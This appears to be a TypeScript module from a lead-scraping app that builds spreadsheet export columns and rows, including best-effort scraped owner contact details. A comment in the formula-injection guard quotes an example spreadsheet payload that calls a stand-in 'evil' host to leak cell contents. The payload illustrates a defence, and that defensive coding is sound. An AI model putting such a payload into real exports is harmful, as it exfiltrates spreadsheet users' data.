import type { HydratedDocument } from "mongoose";
import type { IScrapeResult } from "@/models/ScrapeResult";
import { ALL_SCRAPE_FIELDS, FIELD_LABELS, ALL_DERIVED_FIELDS, DERIVED_FIELD_LABELS, type ScrapeField } from "@/lib/scrape/fields";

export type ExportColumn = { key: string; header: string };

/**
 * Columns are built from `job.requestedFields`, in the app's canonical field
 * order (not whatever order they happened to be requested in). Owner-
 * enrichment columns, when present, are appended last and always carry
 * "(Best-Effort)" in the header — never let them read as equivalent in
 * reliability to the core scraped fields. See CLAUDE.md's two-tier note.
 *
 * `includeDerivedFields` is only ever true for the admin cross-customer
 * leads export, which is job-agnostic and always shows the full derived
 * road/city/postcode/subcontinentalGrocery set (see
 * app/api/admin/leads/export/route.ts) — the per-job customer export never
 * passes this, so its columns are unaffected. `serialNumber` is prepended
 * as the very first column, before the core scraped fields — per user
 * request, it needs to be the leftmost column so it reads as a literal
 * row-number reference when scanning the sheet.
 */
export function buildExportColumns(
  requestedFields: string[],
  enrichmentRequested: boolean,
  includeDerivedFields = false
): ExportColumn[] {
  const fields = ALL_SCRAPE_FIELDS.filter((f) => requestedFields.includes(f));
  const columns: ExportColumn[] = fields.map((f) => ({ key: f, header: FIELD_LABELS[f] }));

  if (includeDerivedFields) {
    columns.unshift({ key: "serialNumber", header: "Serial" });
    columns.push(...ALL_DERIVED_FIELDS.map((f) => ({ key: f, header: DERIVED_FIELD_LABELS[f] })));
  }

  if (enrichmentRequested) {
    columns.push(
      { key: "enrichment.ownerName", header: "Owner Name (Best-Effort)" },
      { key: "enrichment.ownerEmail", header: "Owner Email (Best-Effort)" },
      { key: "enrichment.ownerPhone", header: "Owner Phone (Best-Effort)" },
      { key: "enrichment.ownerAddress", header: "Owner Address (Best-Effort)" },
      { key: "enrichment.socialLinks.facebook", header: "Facebook (Best-Effort)" },
      { key: "enrichment.socialLinks.instagram", header: "Instagram (Best-Effort)" },
      { key: "enrichment.socialLinks.linkedin", header: "LinkedIn (Best-Effort)" },
      { key: "enrichment.socialLinks.twitter", header: "Twitter/X (Best-Effort)" },
      { key: "enrichment.socialLinks.tiktok", header: "TikTok (Best-Effort)" },
      { key: "enrichment.socialLinks.youtube", header: "YouTube (Best-Effort)" },
      { key: "enrichment.confidence", header: "Confidence (Best-Effort)" }
    );
  }

  return columns;
}

function coreFieldValue(result: HydratedDocument<IScrapeResult>, field: ScrapeField): string {
  switch (field) {
    case "location":
      return result.location ? `${result.location.lat},${result.location.lng}` : "";
    case "hours":
      return result.hours ? JSON.stringify(result.hours) : "";
    default:
      return result[field] != null ? String(result[field]) : "";
  }
}

// CSV/XLSX formula-injection guard (OWASP-standard mitigation). Core fields
// come from scraped Maps/Places data and enrichment fields come from
// arbitrary third-party business websites via the AI extraction step — both
// are attacker-influenceable content that Excel/Sheets would otherwise
// interpret as a live formula (e.g. an ownerEmail of
// `=HYPERLINK("http://evil/leak?"&A1)`). Prefixing with a single quote
// forces spreadsheet apps to treat the value as inert text.
const FORMULA_TRIGGER_CHARS = new Set(["=", "+", "-", "@", "\t", "\r"]);

function sanitizeForSpreadsheet(value: string): string {
  if (value.length > 0 && FORMULA_TRIGGER_CHARS.has(value[0])) {
    return `'${value}`;
  }
  return value;
}

export function buildExportRow(
  result: HydratedDocument<IScrapeResult>,
  columns: ExportColumn[]
): Record<string, string> {
  const row: Record<string, string> = {};

  for (const col of columns) {
    let value: string;
    switch (col.key) {
      case "enrichment.ownerName":
        value = result.enrichment?.ownerName ?? "";
        break;
      case "enrichment.ownerEmail":
        value = result.enrichment?.ownerEmail ?? "";
        break;
      case "enrichment.ownerPhone":
        value = result.enrichment?.ownerPhone ?? "";
        break;
      case "enrichment.ownerAddress":
        value = result.enrichment?.ownerAddress ?? "";
        break;
      case "enrichment.socialLinks.facebook":
        value = result.enrichment?.socialLinks?.facebook ?? "";
        break;
      case "enrichment.socialLinks.instagram":
        value = result.enrichment?.socialLinks?.instagram ?? "";
        break;
      case "enrichment.socialLinks.linkedin":
        value = result.enrichment?.socialLinks?.linkedin ?? "";
        break;
      case "enrichment.socialLinks.twitter":
        value = result.enrichment?.socialLinks?.twitter ?? "";
        break;
      case "enrichment.socialLinks.tiktok":
        value = result.enrichment?.socialLinks?.tiktok ?? "";
        break;
      case "enrichment.socialLinks.youtube":
        value = result.enrichment?.socialLinks?.youtube ?? "";
        break;
      case "enrichment.confidence":
        value = result.enrichment?.confidence ?? "";
        break;
      case "road":
        value = result.road ?? "";
        break;
      case "city":
        value = result.city ?? "";
        break;
      case "postcode":
        value = result.postcode ?? "";
        break;
      case "subcontinentalGrocery":
        value = result.subcontinentalGrocery ? "Yes" : "No";
        break;
      case "serialNumber":
        value = result.serialNumber != null ? String(result.serialNumber) : "";
        break;
      default:
        value = coreFieldValue(result, col.key as ScrapeField);
    }
    row[col.key] = sanitizeForSpreadsheet(value);
  }

  return row;
}
